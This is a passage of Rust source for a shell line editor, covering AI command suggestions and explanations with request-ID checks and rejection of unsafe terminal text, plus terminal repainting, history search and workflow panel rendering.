    /// id reaches the request wherever it is — still queued, or already in the
    /// transport child, whose process group the worker then kills.
    fn invalidate_ai_request(&mut self, restore_input: bool) {
        if let (Some(active), Some(worker)) = (self.active_ai_request, self.ai_worker.as_ref()) {
            worker.cancel(active.request_id);
        }
        self.active_ai_request = None;
        if restore_input {
            self.restore_ai_input();
        } else {
            self.ai_saved_input = None;
        }

        // Free any occupied response slot now. A response that arrives after
        // this drain is rejected by its request ID on the next periodic drain.
        while self
            .ai_worker
            .as_ref()
            .and_then(AiWorker::try_recv)
            .is_some()
        {}
    }

    fn cancel_ai_for_user_input(&mut self) -> Option<AiRequestKind> {
        let kind = self.active_ai_request.map(|request| request.kind);
        if kind.is_some() {
            self.invalidate_ai_request(true);
        }
        kind
    }

    fn begin_ai_request(
        &mut self,
        kind: AiRequestKind,
        prompt: String,
        context: AiContext,
    ) -> bool {
        // Beginning a new operation supersedes any older prompt, even if the
        // worker has not finished it yet.
        self.invalidate_ai_request(true);
        self.ai_explanation = None;
        self.ai_error = None;

        let Some(request_id) = self.ai_request_sequence.checked_add(1) else {
            self.ai_error = Some("AI error: request ID space exhausted".to_string());
            return false;
        };
        self.ai_request_sequence = request_id;
        let request = AiRequest {
            request_id,
            kind,
            prompt,
            context,
        };
        let Some(worker) = self.ai_worker.as_ref() else {
            return false;
        };
        if let Err(error) = worker.request(request) {
            // A trigger that silently does nothing is indistinguishable from a
            // dead keybinding. Name which of the two happened.
            self.ai_error = Some(
                match error {
                    AiSubmitError::Busy => {
                        "AI error: the previous request is still stopping; press again"
                    }
                    AiSubmitError::Unavailable => "AI error: the AI worker is not running",
                }
                .to_string(),
            );
            return false;
        }
        self.active_ai_request = Some(ActiveAiRequest { request_id, kind });
        true
    }

    fn trigger_ai_generate(
        &mut self,
        prompt_text: &str,
        state: &ShellState,
        history: &History,
    ) -> bool {
        if self.ai_worker.is_none() {
            return false;
        }
        self.invalidate_ai_request(true);
        let ctx = self.build_ai_context(state, history);
        if !self.begin_ai_request(AiRequestKind::Generate, prompt_text.to_string(), ctx) {
            return false;
        }
        self.snapshot_ai_input();
        self.buffer.clear();
        self.buffer.push_str("[AI...]");
        self.cursor = self.buffer.len();
        true
    }

    fn trigger_ai_fix(&mut self, state: &ShellState, history: &History) -> bool {
        if self.last_error_info.is_none() || self.ai_worker.is_none() {
            return false;
        }
        self.invalidate_ai_request(true);
        let ctx = self.build_ai_context(state, history);
        if !self.begin_ai_request(AiRequestKind::Fix, String::new(), ctx) {
            return false;
        }
        self.snapshot_ai_input();
        self.buffer.clear();
        self.buffer.push_str("[AI fixing...]");
        self.cursor = self.buffer.len();
        true
    }

    fn trigger_ai_explain(&mut self, state: &ShellState, history: &History) -> bool {
        if self.ai_worker.is_none() {
            return false;
        }
        self.invalidate_ai_request(true);
        let mut ctx = self.build_ai_context(state, history);
        ctx.last_error = None;
        let command = self.buffer.clone();
        self.begin_ai_request(AiRequestKind::Explain, command, ctx)
    }

    /// Apply only the response currently authorized by both ID and operation
    /// kind. Returns whether visible editor state changed.
    fn apply_ai_response(&mut self, response: AiResponse) -> bool {
        let Some(active) = self.active_ai_request else {
            return false;
        };
        if response.request_id() != active.request_id {
            return false;
        }
        self.active_ai_request = None;

        match (active.kind, response) {
            (
                AiRequestKind::Generate | AiRequestKind::Fix,
                AiResponse::Suggestion { command, .. },
            ) => {
                if !crate::terminal_text::is_safe_inline(&command) {
                    self.restore_ai_input();
                    self.ai_error =
                        Some("AI error: suggestion contained invisible terminal text".to_string());
                    return true;
                }
                if let Some(saved) = self.ai_saved_input.take() {
                    if !saved.buffer.is_empty() {
                        self.record_edit(Some((saved.buffer, saved.cursor)));
                    }
                }
                self.ai_explanation = None;
                self.ai_error = None;
                self.buffer.clear();
                self.cursor = 0;
                self.suggestion = Some(command);
                true
            }
            (AiRequestKind::Explain, AiResponse::Explanation { explanation, .. }) => {
                let explanation = match crate::ai::validate_explanation(&explanation) {
                    Ok(explanation) => explanation,
                    Err(_) => {
                        self.restore_ai_input();
                        self.ai_explanation = None;
                        self.ai_error = Some(
                            "AI error: explanation contained unsafe terminal text".to_string(),
                        );
                        return true;
                    }
                };
                // The explanation has no path to either executable state:
                // buffer and suggestion deliberately remain untouched.
                self.ai_saved_input = None;
                self.ai_explanation = Some(explanation);
                self.ai_error = None;
                true
            }
            (_, AiResponse::Error { message, .. }) => {
                self.restore_ai_input();
                self.ai_explanation = None;
                self.ai_error = Some(format_ai_error(&message));
                true
            }
            _ => {
                // A type/operation mismatch is a protocol error. In
                // particular, a Suggestion tagged with an Explain ID is never
                // allowed to become executable state.
                self.restore_ai_input();
                self.ai_explanation = None;
                self.ai_error = Some("AI error: mismatched response type".to_string());
                true
            }
        }
    }

    fn drain_ai_responses(&mut self) -> bool {
        let mut changed = false;
        while let Some(response) = self.ai_worker.as_ref().and_then(AiWorker::try_recv) {
            changed |= self.apply_ai_response(response);
        }
        changed
    }

    fn update_suggestion(&mut self, history: &History, state: &ShellState) {
        if self.search_mode.is_some() {
            return;
        }
        // A ghost is only painted and accepted at the end of the draft.
        // Avoid history scans and filesystem probes while editing its middle.
        if self.cursor != self.buffer.len()
            || self.completion_menu.is_some()
            || self.workflow_mode.is_some()
        {
            self.suggestion = None;
            return;
        }
        let ctx = suggest::SuggestionContext {
            git_branch: state.cached_git_branch.as_deref(),
            git_remote: state.cached_git_remote.as_deref(),
            git_branches: &state.cached_git_branches,
            known_commands: state.path_cache_if_scanned(),
            aliases: Some(&state.aliases),
            git_has_staged: state.cached_git_has_staged,
            git_has_unstaged: state.cached_git_has_unstaged,
            git_has_conflicts: state.cached_git_has_conflicts,
            git_ahead: state.cached_git_ahead,
            git_behind: state.cached_git_behind,
            last_command: state.last_command.as_deref(),
            last_exit_code: state.last_exit_code,
        };
        self.suggestion = suggest::suggest(&self.buffer, history, &ctx)
            .filter(|suggestion| crate::terminal_text::is_safe_inline(suggestion));
    }

    /// Re-read the PTY's window size, reporting whether it changed.
    ///
    /// Also clears the SIGWINCH flag, though the size is polled rather than
    /// gated on it: the row bookkeeping in `repaint` is only correct for the
    /// width the terminal really has, and a missed signal must not freeze the
    /// editor on the size it happened to see at startup.
    fn refresh_terminal_size(&mut self) -> bool {
        SIGWINCH_RECEIVED.swap(false, Ordering::SeqCst);
        match crate::environment::query_terminal_size() {
            Some((w, h)) if (w, h) != (self.terminal_width, self.terminal_height) => {
                self.terminal_width = w;
                self.terminal_height = h;
                true
            }
            _ => false,
        }
    }

    fn repaint(&mut self, state: &mut ShellState) -> io::Result<()> {
        // Batch menu rows so line-buffered stdout doesn't send one partial
        // frame per newline. repaint_with_options explicitly flushes the frame.
        if self.completion_menu.is_some() || self.search_mode.is_some() {
            return self.repaint_with_options(state, false, false, io::BufWriter::new(stdout()));
        }
        self.repaint_with_options(state, false, false, stdout())
    }

    fn repaint_for_submit(&mut self, state: &mut ShellState, out: impl Write) -> io::Result<()> {
        self.repaint_with_options(state, true, false, out)
    }

    fn repaint_on_resize(&mut self, state: &mut ShellState) -> io::Result<()> {
        let old_width = self.terminal_width;
        if self.refresh_terminal_size() {
            self.repaint_with_options(state, false, self.terminal_width != old_width, stdout())?;
        }
        Ok(())
    }

    fn repaint_with_options(
        &mut self,
        state: &mut ShellState,
        submitting: bool,
        width_changed: bool,
        mut out: impl Write,
    ) -> io::Result<()> {
        let show_hint = !submitting
            && self.search_mode.is_none()
            && self.workflow_mode.is_none()
            && self.completion_menu.is_none()
            && self.ai_explanation.is_none()
            && self.ai_error.is_none();
        let hint = if show_hint {
            crate::signature::hint_for(&self.buffer, self.cursor, &state.user_signatures)
        } else {
            None
        };
        let plain_input =
            show_hint && (self.suggestion.is_none() || self.cursor != self.buffer.len());

        if state.editing_mode == crate::environment::EditingMode::Vi {
            match self.vi_mode {
                ViMode::Normal => {
                    out.queue(Print("\x1b[1 q"))?;
                }
                ViMode::Insert => {
                    out.queue(Print("\x1b[5 q"))?;
                }
            }
        }

        // Reuse the painted rows across wraps and hard newlines. Moving
        // onto a not-yet-materialized exact wrap needs a full repaint so
        // that the terminal can scroll and save the new prompt origin.
        if plain_input && !width_changed {
            if let Some(previous) = &mut self.painted_input {
                if previous.cursor != self.cursor
                    && previous.hint == hint
                    && previous.clipped_at.is_none_or(|end| self.cursor < end)
                    && previous.buffer == self.buffer
                {
                    let (input_row, col) = previous.caret(self.cursor, self.terminal_width);
                    let row = previous.rows_above.saturating_add(input_row);
                    if row <= previous.last_input_row
                        && row_visible(row, self.last_rendered_lines, self.terminal_height)
                    {
                        if row < self.last_cursor_row {
                            out.queue(MoveUp(self.last_cursor_row - row))?;
                        } else if row > self.last_cursor_row {
                            out.queue(MoveDown(row - self.last_cursor_row))?;
                        }
                        out.queue(MoveToColumn(col))?;
                        out.flush()?;
                        previous.cursor = self.cursor;
                        self.last_cursor_row = row;
                        return Ok(());
                    }
                }
            }
        }
        let previous = self.painted_input.take();
        let mut painted_layout = None;

        let rows_to_prompt = if width_changed && self.prompt_origin_saved {
            // The terminal has already reflowed the rows the editor painted.
            // Its saved cursor follows the prompt origin through that resize.
            out.queue(cursor::RestorePosition)?;
            0
        } else {
            self.last_cursor_row
        };
        out.queue(MoveToColumn(0))?;
        if rows_to_prompt > 0 {
            out.queue(MoveUp(rows_to_prompt))?;
        }
        out.queue(Clear(ClearType::FromCursorDown))?;

        let mut rendered_lines: u16 = 0;
        #[allow(unused_assignments)]
        let mut cursor_row: u16 = 0;
        #[allow(unused_assignments)]
        let mut cursor_col: u16 = 0;

        if let Some(ref search) = self.search_mode {
            let count = search.rich_results.len();
            let sel = if count > 0 { search.selected + 1 } else { 0 };

            // Reserve the last column for the insertion caret. Hide the
            // counter on narrow terminals before sacrificing the query.
            let tw = self.terminal_width as usize;
            let progress = format!("[{sel}/{count}] ");
            let mut available = tw.saturating_sub(1);
            if available >= " SEARCH ".len() + progress.len() + 4 {
                out.queue(SetForegroundColor(Color::Magenta))?;
                out.queue(SetAttribute(Attribute::Bold))?;
                out.queue(Print(" SEARCH "))?;
                out.queue(ResetColor)?;
                out.queue(SetForegroundColor(Color::Yellow))?;
                out.queue(Print(&progress))?;
                out.queue(ResetColor)?;
                available -= " SEARCH ".len() + progress.len();
            }
            if available >= 3 {
                out.queue(Print("❯ "))?;
                available -= 2;
            }
            let (query_display, query_caret) =
                history_query_window(&search.query, search.cursor, available);
            out.queue(Print(query_display))?;
            cursor_col = (tw.saturating_sub(1) - available + query_caret) as u16;
            cursor_row = 0;

            // Start each row explicitly, without scrolling the query off a
            // short terminal by printing a final blank line.
            let max_show = SearchMode::page_size(self.terminal_width, self.terminal_height);
            let offset = centered_scroll_offset(search.selected, count, max_show);
            let home = std::cell::LazyCell::new(dirs::home_dir);
            for (i, (cmd, indices, ts, cwd)) in search
                .rich_results
                .iter()
                .enumerate()
                .skip(offset)
                .take(max_show)
            {
                out.queue(Print("\r\n"))?;
                rendered_lines += 1;
                let is_sel = i == search.selected;

                // Selection marker
                if is_sel {
                    out.queue(SetForegroundColor(Color::Green))?;
                    out.queue(SetAttribute(Attribute::Bold))?;
                    out.queue(Print("▸ "))?;
                } else {
                    out.queue(Print("  "))?;
                }

                // Time + cwd (right-aligned info)
                let time_str = if tw >= 24 {
                    History::format_relative_time(*ts)
                } else {
                    String::new()
                };
                let (cwd_str, cwd_width) = match cwd {
                    Some(path) if tw >= 36 => history_panel_text(
                        &prompt::abbreviated_cwd(std::path::Path::new(path), home.as_deref()),
                        (tw / 3).min(40),
                    ),
                    _ => (String::new(), 0),
                };

                // Command with match highlighting
                let cmd_max = if time_str.is_empty() && cwd_str.is_empty() {
                    tw.saturating_sub(2)
                } else {
                    tw.saturating_sub(time_str.len() + cwd_width + 8)
                };
                let (cmd_fragments, cmd_width) = history_result_fragments(cmd, indices, cmd_max);

                if is_sel {
                    out.queue(SetAttribute(Attribute::Bold))?;
                }

                // Render command with highlighted match chars
                for (fragment, matched) in &cmd_fragments {
                    if *matched {
                        out.queue(SetForegroundColor(Color::Yellow))?;
                        out.queue(SetAttribute(Attribute::Bold))?;
                        out.queue(Print(fragment))?;
                        if is_sel {
                            out.queue(SetForegroundColor(Color::Green))?;
                        } else {
                            out.queue(ResetColor)?;
                        }
                    } else {
                        out.queue(Print(fragment))?;
                    }
                }

                out.queue(ResetColor)?;

                // Metadata (dim, right side)
                if !time_str.is_empty() || !cwd_str.is_empty() {
                    let pad = tw.saturating_sub(cmd_width + time_str.len() + cwd_width + 6);
                    if pad > 0 && pad < tw {
                        out.queue(Print(" ".repeat(pad.min(40))))?;
                    }
                    out.queue(SetAttribute(Attribute::Dim))?;
                    if !cwd_str.is_empty() {
                        out.queue(SetForegroundColor(Color::Blue))?;
                        out.queue(Print(&cwd_str))?;
                        out.queue(Print(" "))?;
                    }
                    if !time_str.is_empty() {
                        out.queue(SetForegroundColor(Color::DarkGrey))?;
                        out.queue(Print(&time_str))?;
                    }
                    out.queue(ResetColor)?;
                }
            }

            if count > max_show && tw >= 16 && rendered_lines + 1 < self.terminal_height {
                out.queue(Print("\r\n"))?;
                rendered_lines += 1;
                out.queue(SetAttribute(Attribute::Dim))?;
                out.queue(Print(format!("  ... +{} more", count - max_show)))?;
                out.queue(ResetColor)?;
            }
        } else {
            // Render prompt (cached — only recomputed at read_line entry).
            // All row accounting is in visual rows: an over-wide line
            // soft-wraps, and counting hard newlines alone makes the next
            // repaint's cursor-up stop short of the top, leaving one more
            // stale copy of the prompt behind per keystroke. The prompt's
            // last line shares its row with the buffer's first line, so its
            // own wrap extras belong to `input_geometry` below, not here.
            let prompt_last_line = self
                .cached_prompt
                .rsplit('\n')
                .next()
                .unwrap_or(&self.cached_prompt);
            let columns = usize::from(self.terminal_width.max(1));
            let prompt_width = painted_extent(0, prompt_last_line, columns);
            let rows_above_input = rows_consumed(&self.cached_prompt, self.terminal_width)
                .saturating_sub(wrap_extra_rows(prompt_width, self.terminal_width));
            rendered_lines += rows_above_input;
            out.queue(Print(&self.cached_prompt))?;

            let cont_prompt = prompt::render_continuation_prompt();
            let continuation_width = painted_extent(0, &cont_prompt, columns);
            let ghost = self
                .suggestion
                .as_deref()
                .filter(|_| self.cursor == self.buffer.len())
                .unwrap_or_default();
            // Paint the duration while still on the prompt row. Waiting
            // until after a multiline draft would overwrite its last line.
            let rprompt_w = prompt::rprompt_width(state);
            if rprompt_w > 0 {
                let first_width = match self.buffer.split_once('\n') {
                    Some((first, _)) => display_width(first),
                    None => display_width(&self.buffer) + display_width(ghost),
                };
                if prompt_width + first_width + rprompt_w + 2 < columns {
                    out.queue(cursor::SavePosition)?;
                    out.queue(MoveToColumn((columns - rprompt_w) as u16))?;
                    out.queue(Print(prompt::render_rprompt(state)))?;
                    out.queue(cursor::RestorePosition)?;
                }
            }
            let menu_rows = self
                .completion_menu
                .as_ref()
                .map_or(0, |menu| menu.rows(self.terminal_height));
            let input_height = self.terminal_height.saturating_sub(menu_rows).max(1);
            let mut display = self.buffer.as_str();
            let geometry = (!submitting).then(|| {
                let measure = |text| {
                    input_geometry(
                        prompt_width,
                        continuation_width,
                        text,
                        self.cursor,
                        ghost,
                        self.terminal_width,
                    )
                };
                let full = measure(display);
                // A terminal cannot move the caret back into scrollback. If
                // the suffix would push it offscreen, leave some context below
                // the caret and show an ellipsis. Submit always prints it all.
                if (plain_input || self.completion_menu.is_some())
                    && full.extra_rows.saturating_sub(full.cursor_row) >= input_height
                {
                    let last = full
                        .cursor_row
                        .saturating_add(input_height.saturating_sub(2) / 2);
                    let end =
                        input_prefix_end(display, prompt_width, continuation_width, columns, last);
                    display = &display[..end.max(self.grapheme_end_at(self.cursor))];
                    measure(display)
                } else {
                    full
                }
            });

            // Render highlighted buffer with continuation prompts
            let spans = highlighter::highlight(display, state);
            for span in &spans {
                if let Some(color) = span.fg {
                    out.queue(SetForegroundColor(color))?;
                }
                if span.bold {
                    out.queue(SetAttribute(Attribute::Bold))?;
                }
                if span.underline {
                    out.queue(SetAttribute(Attribute::Underlined))?;
                }
                // Handle newlines within spans — insert continuation prompt
                let mut lines = span.text.split('\n').peekable();
                while let Some(line) = lines.next() {
                    out.queue(Print(line))?;
                    if lines.peek().is_some() {
                        out.queue(ResetColor)?;
                        out.queue(SetAttribute(Attribute::Reset))?;
                        out.queue(Print("\r\n"))?;
                        out.queue(Print(&cont_prompt))?;
                        // Rows are accounted by `input_geometry` below, which
                        // also sees the soft wraps this count would miss.
                        // Re-apply colors for next segment
                        if let Some(color) = span.fg {
                            out.queue(SetForegroundColor(color))?;
                        }
                        if span.bold {
                            out.queue(SetAttribute(Attribute::Bold))?;
                        }
                    }
                }
                out.queue(ResetColor)?;
                out.queue(SetAttribute(Attribute::Reset))?;
            }

            let Some(mut geometry) = geometry else {
                // The cursor is at the end of the painted input. Start output
                // below it before any editing caret movement or auxiliary UI.
                // This also takes a pending wrap directly to the output row.
                out.queue(Print("\r\n"))?;
                return out.flush();
            };

            // A long history suggestion must not scroll the typed text
            // offscreen, even after a resize. Discard it as well as hiding
            // it so Right cannot accept an invisible suffix.
            if !ghost.is_empty()
                && geometry.extra_rows.saturating_sub(geometry.cursor_row) >= input_height
            {
                self.suggestion = None;
                geometry = input_geometry(
                    prompt_width,
                    continuation_width,
                    display,
                    self.cursor,
                    "",
                    self.terminal_width,
                );
            } else if !ghost.is_empty() {
                out.queue(SetForegroundColor(Color::DarkGrey))?;
                out.queue(Print(ghost))?;
                out.queue(ResetColor)?;
            }
            let clipped_at = (display.len() < self.buffer.len()).then_some(display.len());
            rendered_lines = rendered_lines.saturating_add(geometry.extra_rows);
            cursor_row = rows_above_input.saturating_add(geometry.cursor_row);
            cursor_col = geometry.cursor_col;
            // At an exact wrap, reserve the pending caret row before a hint,
            // menu or truncation marker can occupy it.
            if cursor_row > rendered_lines {
                out.queue(Print("\r\n"))?;
                rendered_lines = cursor_row;
            }
            if plain_input {
                painted_layout = Some((
                    prompt_width,
                    continuation_width,
                    rows_above_input,
                    rendered_lines,
                    clipped_at,
                ));
            }

            if let Some(ref explanation) = self.ai_explanation {
                out.queue(Print("\r\n"))?;
                out.queue(SetForegroundColor(Color::Cyan))?;
                out.queue(SetAttribute(Attribute::Bold))?;
                out.queue(Print("AI explanation"))?;
                out.queue(ResetColor)?;
                out.queue(SetAttribute(Attribute::Reset))?;
                rendered_lines += 1;
                for line in explanation.split('\n') {
                    out.queue(Print("\r\n"))?;
                    out.queue(SetForegroundColor(Color::DarkGrey))?;
                    out.queue(Print(line))?;
                    out.queue(ResetColor)?;
                    rendered_lines += 1 + wrap_extra_rows(display_width(line), self.terminal_width);
                }
            } else if let Some(ref error) = self.ai_error {
                out.queue(Print("\r\n"))?;
                out.queue(SetForegroundColor(Color::Red))?;
                out.queue(Print(error))?;
                out.queue(ResetColor)?;
                rendered_lines += 1 + wrap_extra_rows(display_width(error), self.terminal_width);
            } else if clipped_at.is_some() && input_height > 1 {
                out.queue(Print("\r\n"))?;
                out.queue(SetAttribute(Attribute::Dim))?;
                out.queue(Print("…"))?;
                out.queue(SetAttribute(Attribute::Reset))?;
                rendered_lines = rendered_lines.saturating_add(1);
            } else if let Some(hint) = &hint {
                let last = rendered_lines
                    .saturating_add(1)
                    .saturating_add(rows_consumed(hint, self.terminal_width));
                if row_visible(cursor_row, last, self.terminal_height) {
                    out.queue(Print("\r\n"))?;
                    out.queue(Print(hint))?;
                    rendered_lines = last;
                } else {
                    // A later cursor move might leave room for the hint.
                    painted_layout = None;
                }
            }
        }

        if let Some(menu) = &self.completion_menu {
            rendered_lines = rendered_lines.saturating_add(menu.render(
                &mut out,
                self.terminal_width,
                self.terminal_height,
            )?);
        }

        // Render workflow panel if active
        if let Some(ref wf_mode) = self.workflow_mode {
            out.queue(Print("\r\n"))?;
            rendered_lines += 1;

            if let Some(ref session) = wf_mode.session {
                let workflow = session.workflow();
                let parameter = session.current_placeholder();
                out.queue(SetForegroundColor(Color::Magenta))?;
                out.queue(SetAttribute(Attribute::Bold))?;
                out.queue(Print(" WORKFLOW "))?;
                out.queue(ResetColor)?;
                out.queue(SetForegroundColor(Color::Yellow))?;
                let progress = format!(
                    " [{}/{}]",
                    session.current_index() + 1,
                    session.parameter_count()
                );
                let max_name_width = (self.terminal_width as usize)
                    .saturating_sub(display_width(" WORKFLOW ") + display_width(&progress));
                let (workflow_name, _) = history_panel_text(&workflow.name, max_name_width);
                let header = format!("{workflow_name}{progress}");
                out.queue(Print(&header))?;
                out.queue(ResetColor)?;
                out.queue(Print("\r\n"))?;
                rendered_lines += 1 + wrap_extra_rows(
                    display_width(" WORKFLOW ") + display_width(&header),
                    self.terminal_width,
                );

                if let Some(parameter) = parameter {
                    let parameter_prefix = "  ";
                    let max_parameter_width = (self.terminal_width as usize)
                        .saturating_sub(display_width(parameter_prefix));
                    let (parameter_name, parameter_width) =
                        history_panel_text(&parameter.name, max_parameter_width);
                    out.queue(SetForegroundColor(Color::Cyan))?;
                    out.queue(SetAttribute(Attribute::Bold))?;
                    out.queue(Print(format!("{parameter_prefix}{parameter_name}")))?;
                    out.queue(ResetColor)?;
                    let mut parameter_line_width =
                        display_width(parameter_prefix) + parameter_width;
                    if let Some(description) = parameter.description.as_deref() {
                        let separator = " — ";
                        let separator_width = display_width(separator);
                        let max_description = (self.terminal_width as usize)
                            .saturating_sub(parameter_line_width + separator_width);
                        let (description, description_width) =
                            history_panel_text(description, max_description);
                        if !description.is_empty() {
                            out.queue(SetAttribute(Attribute::Dim))?;
                            out.queue(Print(format!("{separator}{description}")))?;
                            out.queue(SetAttribute(Attribute::Reset))?;
                            parameter_line_width += separator_width + description_width;
                        }
                    }
                    out.queue(Print("\r\n"))?;
                    rendered_lines +=
                        1 + wrap_extra_rows(parameter_line_width, self.terminal_width);

                    if let Some(default) = parameter.default.as_deref() {
                        let (default, _) = history_panel_text(
                            default,
                            (self.terminal_width as usize).saturating_sub(13),
                        );
                        let line = format!("  default: {default}");
                        out.queue(SetForegroundColor(Color::DarkGrey))?;
                        out.queue(Print(&line))?;
                        out.queue(ResetColor)?;
                        out.queue(Print("\r\n"))?;
                        rendered_lines +=
                            1 + wrap_extra_rows(display_width(&line), self.terminal_width);
                    }

                    let value = session.current_value().unwrap_or_default();
                    let (value, _) =
                        history_panel_text(value, (self.terminal_width as usize).saturating_sub(5));
                    let line = format!("  ❯ {value}");
                    out.queue(SetForegroundColor(Color::Green))?;
                    out.queue(SetAttribute(Attribute::Bold))?;
                    out.queue(Print(&line))?;
                    out.queue(ResetColor)?;
                    out.queue(Print("\r\n"))?;
                    rendered_lines +=
                        1 + wrap_extra_rows(display_width(&line), self.terminal_width);

                    if !parameter.suggestions.is_empty() {
                        let total = parameter.suggestions.len();
                        let selected = wf_mode.suggestion_selected.unwrap_or(0).min(total - 1);
                        let max_visible = 5usize.min(total);
                        let offset = centered_scroll_offset(selected, total, max_visible);
                        out.queue(SetForegroundColor(Color::DarkGrey))?;
                        out.queue(Print("  suggestions (Tab/↑/↓):"))?;
                        out.queue(ResetColor)?;
                        out.queue(Print("\r\n"))?;
                        rendered_lines += 1 + wrap_extra_rows(
                            display_width("  suggestions (Tab/↑/↓):"),
                            self.terminal_width,
                        );
                        for (index, suggestion) in parameter
                            .suggestions
                            .iter()
                            .enumerate()
                            .skip(offset)
                            .take(max_visible)
                        {
                            let selected = wf_mode.suggestion_selected == Some(index);
                            if selected {
                                out.queue(SetBackgroundColor(Color::Rgb {
                                    r: 50,
                                    g: 50,
                                    b: 80,
                                }))?;
                                out.queue(SetForegroundColor(Color::White))?;
                                out.queue(SetAttribute(Attribute::Bold))?;
                            } else {
                                out.queue(SetForegroundColor(Color::DarkGrey))?;
                            }
                            let (suggestion, _) = history_panel_text(
                                suggestion,
                                (self.terminal_width as usize).saturating_sub(6),
                            );
                            let line = format!("    {suggestion}");
                            out.queue(Print(&line))?;
                            out.queue(SetBackgroundColor(Color::Reset))?;
                            out.queue(ResetColor)?;
                            out.queue(SetAttribute(Attribute::Reset))?;
                            out.queue(Print("\r\n"))?;
                            rendered_lines +=
                                1 + wrap_extra_rows(display_width(&line), self.terminal_width);
                        }
                    }

                    if let Ok(preview) = session.preview() {
                        let (preview, _) = history_panel_text(
                            &preview,
                            (self.terminal_width as usize).saturating_sub(12),
                        );
                        let line = format!("  command: {preview}");
                        out.queue(SetForegroundColor(Color::DarkGrey))?;
                        out.queue(Print(&line))?;
                        out.queue(ResetColor)?;
                        out.queue(Print("\r\n"))?;
                        rendered_lines +=
                            1 + wrap_extra_rows(display_width(&line), self.terminal_width);
                    }
                }
            } else {
                let total = wf_mode.results.len();
                let position = if total == 0 {
                    0
                } else {
                    wf_mode.selected.min(total - 1) + 1
                };
                out.queue(SetForegroundColor(Color::Magenta))?;
                out.queue(SetAttribute(Attribute::Bold))?;
                out.queue(Print(" WORKFLOWS "))?;
                out.queue(ResetColor)?;
                out.queue(SetForegroundColor(Color::Yellow))?;
                let progress = format!("[{position}/{total}] ");
                out.queue(Print(&progress))?;
                out.queue(ResetColor)?;
                let query_prefix = "❯ ";
                let fixed_width = display_width(" WORKFLOWS ")
                    + display_width(&progress)
                    + display_width(query_prefix);
                let query_width = panel_remaining_width(
                    self.terminal_width,
                    &[" WORKFLOWS ", &progress, query_prefix],
                );
                let (query, _) = history_panel_text(&wf_mode.query, query_width);
                out.queue(Print(format!("{query_prefix}{query}")))?;
                out.queue(Print("\r\n"))?;
                rendered_lines +=
                    1 + wrap_extra_rows(fixed_width + display_width(&query), self.terminal_width);

                let max_show = 10usize
                    .min((self.terminal_height as usize / 3).max(1))
                    .min(total);
                let scroll_offset = centered_scroll_offset(wf_mode.selected, total, max_show);
                if scroll_offset > 0 {
                    let line = format!("  ↑ {scroll_offset} more above");
                    out.queue(SetForegroundColor(Color::DarkGrey))?;
                    out.queue(Print(&line))?;
                    out.queue(ResetColor)?;
                    out.queue(Print("\r\n"))?;
                    rendered_lines +=
                        1 + wrap_extra_rows(display_width(&line), self.terminal_width);
                }

                for (index, workflow) in wf_mode
                    .results
                    .iter()
                    .enumerate()
                    .skip(scroll_offset)
                    .take(max_show)
                {
                    let selected = index == wf_mode.selected;
                    if selected {
                        out.queue(SetBackgroundColor(Color::Rgb {
                            r: 50,
                            g: 50,
                            b: 80,
                        }))?;
                        out.queue(SetForegroundColor(Color::White))?;
                        out.queue(SetAttribute(Attribute::Bold))?;
                        out.queue(Print("▸ "))?;
                    } else {
                        out.queue(Print("  "))?;
                        out.queue(SetForegroundColor(Color::Cyan))?;
                    }
                    let marker_width = display_width("▸ ");
                    let available = (self.terminal_width as usize).saturating_sub(marker_width);
                    let name_column = 20usize.min(available);
                    let (name, name_width) = history_panel_text(&workflow.name, name_column);
                    out.queue(Print(name))?;
                    out.queue(Print(" ".repeat(name_column.saturating_sub(name_width))))?;
                    let max_description = available.saturating_sub(name_column);
                    let (description, description_width) =
                        history_panel_text(&workflow.description, max_description);
                    if !selected {
                        out.queue(SetAttribute(Attribute::Dim))?;
                    }
                    out.queue(Print(description))?;
                    out.queue(SetBackgroundColor(Color::Reset))?;
                    out.queue(ResetColor)?;
                    out.queue(SetAttribute(Attribute::Reset))?;
                    out.queue(Print("\r\n"))?;
                    rendered_lines += 1 + wrap_extra_rows(
                        marker_width + name_column + description_width,
                        self.terminal_width,
                    );

                    if selected {
                        let (preview, _) = history_panel_text(
                            &workflow.command,
                            (self.terminal_width as usize).saturating_sub(6),
                        );
                        let line = format!("    {preview}");
                        out.queue(SetForegroundColor(Color::DarkGrey))?;
                        out.queue(Print(&line))?;
                        out.queue(ResetColor)?;
                        out.queue(Print("\r\n"))?;
                        rendered_lines +=
                            1 + wrap_extra_rows(display_width(&line), self.terminal_width);
                    }
                }

                let below = total.saturating_sub(scroll_offset + max_show);
                if below > 0 {
                    let line = format!("  ↓ {below} more below");
                    out.queue(SetForegroundColor(Color::DarkGrey))?;
                    out.queue(Print(&line))?;
                    out.queue(ResetColor)?;
                    out.queue(Print("\r\n"))?;
                    rendered_lines +=
                        1 + wrap_extra_rows(display_width(&line), self.terminal_width);
                }
            }
        }

        self.last_rendered_lines =
            position_repaint_cursor(&mut out, rendered_lines, cursor_row, cursor_col)?;
        self.last_cursor_row = cursor_row;
        self.prompt_origin_saved = save_prompt_origin(
            &mut out,
            self.last_rendered_lines,
            self.last_cursor_row,
            cursor_col,
            self.terminal_height,
        )?;
        out.flush()?;
        if let Some((prompt_width, continuation_width, rows_above, last_input_row, clipped_at)) =
            painted_layout
        {
            // Bound the paint snapshot by the same budget as an undo
            // snapshot, and never cache a saturated terminal row number.
            if self.buffer.len() <= MAX_EDIT_BYTES
                && self.last_rendered_lines != u16::MAX
                && row_visible(cursor_row, self.last_rendered_lines, self.terminal_height)
            {
                let mut snapshot = previous.unwrap_or_default();
                snapshot.buffer.clone_from(&self.buffer);
                snapshot.cursor = self.cursor;
                snapshot.hint = hint;
                snapshot.prompt_width = prompt_width;
                snapshot.continuation_width = continuation_width;
                snapshot.rows_above = rows_above;
                snapshot.last_input_row = last_input_row;
                snapshot.clipped_at = clipped_at;
                snapshot.checkpoints.clear();
                self.painted_input = Some(snapshot);
            }
        }
        Ok(())
    }

    // Character/cursor helpers

    fn recall_argument(&mut self, history: &History) {
        let (start, end, before) = match &self.argument_recall {
            Some(recall) => (recall.start, self.cursor, recall.entry),
            None => {
                let start = self.grapheme_start_at_cursor();
                (start, start, history.len())
            }
        };
        for entry in (0..before).rev() {
            let Some(word) = history
                .get(entry)
                .and_then(|command| crate::history::HistoryWords::parse(command).last)
            else {
                continue;
            };
            self.buffer.replace_range(start..end, word);
            self.cursor = start + word.len();
            self.argument_recall = Some(ArgumentRecall { start, entry });
            return;
        }
    }

    fn previous_history(&mut self, history: &mut History) {
